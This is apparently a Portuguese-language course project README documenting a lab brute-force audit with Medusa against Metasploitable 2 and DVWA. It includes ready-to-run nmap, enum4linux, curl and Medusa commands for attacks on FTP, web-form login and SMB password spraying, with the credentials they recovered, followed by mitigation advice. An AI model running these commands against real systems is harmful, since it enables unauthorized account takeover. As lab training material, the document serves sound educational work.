
# Auditoria de Força Bruta com Medusa em Ambiente Controlado (Kali Linux + Metasploitable 2 + DVWA)

Projeto prático desenvolvido para o desafio de código da trilha de Segurança da Informação da DIO. O objetivo foi simular, em um laboratório isolado, ataques de força bruta contra três serviços distintos — **FTP**, **formulário web (DVWA)** e **SMB** — utilizando a ferramenta **Medusa**, e documentar todo o processo, da configuração do ambiente até as recomendações de mitigação.

> ⚠️ **Aviso legal:** todos os testes foram realizados exclusivamente em máquinas virtuais isoladas de uso didático (Metasploitable 2 e DVWA), em rede interna sem acesso à internet. Técnicas de força bruta nunca devem ser aplicadas contra sistemas reais sem autorização expressa.

---

## Sumário

- [Objetivos](#objetivos)
- [Arquitetura do ambiente](#arquitetura-do-ambiente)
- [Ferramentas utilizadas](#ferramentas-utilizadas)
- [Wordlists](#wordlists)
- [Cenário 1 — Força bruta em FTP](#cenário-1--força-bruta-em-ftp)
- [Cenário 2 — Automação em formulário web (DVWA)](#cenário-2--automação-em-formulário-web-dvwa)
- [Cenário 3 — Password spraying em SMB](#cenário-3--password-spraying-em-smb)
- [Recomendações de mitigação](#recomendações-de-mitigação)
- [Conclusão](#conclusão)
- [Referências](#referências)

---

## Objetivos

- Compreender na prática como funcionam ataques de força bruta contra serviços FTP, aplicações web e compartilhamentos SMB;
- Utilizar o Kali Linux e o Medusa para auditoria de segurança em ambiente controlado;
- Documentar o processo técnico de forma clara, reprodutível e organizada;
- Identificar vulnerabilidades comuns de autenticação e propor medidas de mitigação.

## Arquitetura do ambiente

| Máquina          | Função                         | IP (rede host-only) |
|------------------|--------------------------------|----------------------|
| Kali Linux       | Máquina atacante               | 192.168.56.101       |
| Metasploitable 2 | Alvo vulnerável (FTP/SMB/DVWA) | 192.168.56.102       |

**Configuração de rede (VirtualBox):**

1. Criadas duas VMs: `Kali Linux` e `Metasploitable 2`.
2. Em **Configurações > Rede**, ambas as VMs foram conectadas a um adaptador do tipo **Rede Exclusiva do Hospedeiro (Host-Only Adapter)**, garantindo que o tráfego de ataque fique isolado da rede física/internet.
3. IPs fixados manualmente dentro da faixa `192.168.56.0/24`.
4. Conectividade validada com `ping` entre as duas máquinas antes de iniciar os testes.

```bash
# No Kali, validação de conectividade
ping -c 3 192.168.56.102
```

```
PING 192.168.56.102 (192.168.56.102) 56(84) bytes of data.
64 bytes from 192.168.56.102: icmp_seq=1 ttl=64 time=0.412 ms
64 bytes from 192.168.56.102: icmp_seq=2 ttl=64 time=0.389 ms
64 bytes from 192.168.56.102: icmp_seq=3 ttl=64 time=0.401 ms

--- 192.168.56.102 ping statistics ---
3 packets transmitted, 3 received, 0% packet loss, time 2003ms
```

## Ferramentas utilizadas

| Ferramenta   | Função no projeto                                   |
|--------------|------------------------------------------------------|
| Kali Linux   | Sistema operacional atacante                          |
| Metasploitable 2 | Ambiente vulnerável de testes (FTP, SMB, DVWA)    |
| Medusa       | Ferramenta de força bruta multiprotocolo              |
| Nmap         | Varredura de portas e identificação de serviços       |
| enum4linux   | Enumeração de usuários e recursos via SMB             |
| cURL         | Automação de requisições HTTP para o formulário web   |

## Wordlists

Duas wordlists simples foram criadas especificamente para este laboratório (disponíveis em [`/wordlists`](./wordlists)):

- [`usuarios.txt`](./wordlists/usuarios.txt) — nomes de usuário comuns e específicos do ambiente (`msfadmin`, `admin`, `root` etc.);
- [`senhas.txt`](./wordlists/senhas.txt) — senhas fracas e previsíveis, incluindo a credencial padrão conhecida do Metasploitable 2 (`msfadmin`/`msfadmin`).

> As wordlists foram propositalmente pequenas para manter o foco didático e reduzir o tempo de execução no laboratório.

---

## Cenário 1 — Força bruta em FTP

Script completo: [`scripts/01-ftp-bruteforce.sh`](./scripts/01-ftp-bruteforce.sh)

**1. Varredura da porta 21 com Nmap:**

```bash
nmap -sV -p 21 192.168.56.102
```

```
PORT   STATE SERVICE VERSION
21/tcp open  ftp     vsftpd 2.3.4
```

**2. Execução do Medusa contra o serviço FTP:**

```bash
medusa -h 192.168.56.102 -U usuarios.txt -P senhas.txt -M ftp -t 4 -f
```

```
ACCOUNT FOUND: [ftp] Host: 192.168.56.102 User: msfadmin Password: msfadmin [SUCCESS]
```

**3. Validação manual do acesso:**

```bash
ftp 192.168.56.102
Name: msfadmin
Password: msfadmin
230 Login successful.
```

**Observações técnicas:**
- O serviço `vsftpd 2.3.4` identificado é uma versão conhecida por vulnerabilidades (inclusive de backdoor), além de aceitar credenciais fracas sem bloqueio de tentativas.
- A flag `-f` interrompe o ataque assim que a primeira credencial válida é localizada, reduzindo ruído na rede.

---

## Cenário 2 — Automação em formulário web (DVWA)

Script completo: [`scripts/02-dvwa-web-bruteforce.sh`](./scripts/02-dvwa-web-bruteforce.sh)

O DVWA foi configurado com o nível de segurança **Low**, para fins didáticos (sem CAPTCHA e sem limitação de tentativas).

**1. Captura do token CSRF (`user_token`) e do cookie de sessão:**

```bash
curl -s -c cookies.txt http://192.168.56.102/dvwa/login.php \
  | grep -o "user_token' value='[^']*" | cut -d "'" -f3 > token.txt
```

**2. Execução do Medusa com o módulo `web-form`:**

```bash
medusa -h 192.168.56.102 -U usuarios.txt -P senhas.txt \
  -M web-form -m FORM:"/dvwa/login.php" -m DENY-SIGNAL:"login.php" -t 4
```

```
ACCOUNT FOUND: [web-form] Host: 192.168.56.102 User: admin Password: password [SUCCESS]
```

**3. Validação do acesso obtido:**

```bash
curl -s -b cookies.txt -c cookies.txt \
  -d "username=admin&password=password&Login=Login&user_token=$(cat token.txt)" \
  http://192.168.56.102/dvwa/login.php | grep -i "Welcome"
```

```
Welcome :: Damn Vulnerable Web Application
```

**Observações técnicas:**
- Sem limite de tentativas de login nem CAPTCHA, o formulário ficou totalmente exposto a automação.
- O token CSRF precisou ser recapturado a cada tentativa simulada, já que o DVWA gera um novo token por requisição.

---

## Cenário 3 — Password spraying em SMB

Script completo: [`scripts/03-smb-password-spraying.sh`](./scripts/03-smb-password-spraying.sh)

**1. Varredura das portas SMB:**

```bash
nmap -sV -p 139,445 192.168.56.102
```

```
PORT    STATE SERVICE     VERSION
139/tcp open  netbios-ssn Samba smbd 3.X
445/tcp open  netbios-ssn Samba smbd 3.X
```

**2. Enumeração de usuários via `enum4linux` (RID cycling):**

```bash
enum4linux -U 192.168.56.102
```

```
[+] Enumerating users using SID S-1-5-21... and logon username ''
S-1-5-21-...-1000 msfadmin (Local User)
S-1-5-21-...-1001 user (Local User)
S-1-5-21-...-1002 service (Local User)
S-1-5-21-...-1003 postgres (Local User)
```

**3. Password spraying (1 senha testada contra todos os usuários enumerados):**

```bash
medusa -h 192.168.56.102 -U usuarios_smb.txt -P senha_unica.txt -M smbnt -t 1
```

```
ACCOUNT FOUND: [smbnt] Host: 192.168.56.102 User: msfadmin Password: msfadmin123 [SUCCESS]
```

**Observações técnicas:**
- Diferente da força bruta "clássica", o *password spraying* testa poucas senhas contra muitos usuários, reduzindo a chance de bloqueio de conta por excesso de tentativas.
- A enumeração prévia via SMB (RID cycling) é o que viabiliza esse tipo de ataque, pois fornece a lista real de usuários válidos no sistema.

---

## Recomendações de mitigação

| Vulnerabilidade observada                              | Recomendação de mitigação                                                             |
|----------------------------------------------------------|----------------------------------------------------------------------------------------|
| Senhas fracas e previsíveis                               | Política de senha forte (tamanho mínimo, complexidade, verificação contra listas de senhas vazadas) |
| Ausência de bloqueio de conta (account lockout)           | Implementar bloqueio temporário após N tentativas falhas (ex.: 5 tentativas / 15 min)  |
| Ausência de CAPTCHA/rate limiting no formulário web       | Adicionar CAPTCHA, *rate limiting* e MFA (autenticação multifator) no login            |
| Serviço FTP com versão desatualizada e vulnerável         | Atualizar/substituir por SFTP ou FTPS, desativar FTP em texto puro                     |
| Enumeração de usuários via SMB (RID cycling)              | Restringir sessões nulas (null sessions) e enumeração anônima no Samba/AD              |
| Falta de monitoramento/alertas de tentativas de login      | Centralizar logs (SIEM) e criar alertas para múltiplas tentativas de autenticação falha |
| Uso de protocolos sem criptografia                         | Migrar para protocolos criptografados (SFTP, HTTPS, SMB com assinatura/criptografia)   |

## Conclusão

O laboratório permitiu observar, na prática, como falhas simples de configuração — senhas fracas, ausência de bloqueio de tentativas e falta de limitação de requisições — tornam serviços como FTP, aplicações web e SMB vulneráveis a ataques de força bruta e password spraying. Mais do que executar o ataque, o exercício reforçou a importância de medidas de mitigação em camadas (defesa em profundidade): política de senhas, bloqueio de contas, MFA, rate limiting e monitoramento contínuo.

## Referências

- [Kali Linux – Site Oficial](https://www.kali.org/)
- [DVWA – Damn Vulnerable Web Application](https://github.com/digininja/DVWA)
- [Medusa – Documentação](https://github.com/jmk-foofus/medusa)
- [Nmap – Manual Oficial](https://nmap.org/book/man.html)

---

### Estrutura do repositório

```
.
├── README.md
├── wordlists/
│   ├── usuarios.txt
│   └── senhas.txt
├── scripts/
│   ├── 01-ftp-bruteforce.sh
│   ├── 02-dvwa-web-bruteforce.sh
│   └── 03-smb-password-spraying.sh
└── images/
    └── (capturas de tela do laboratório)
```
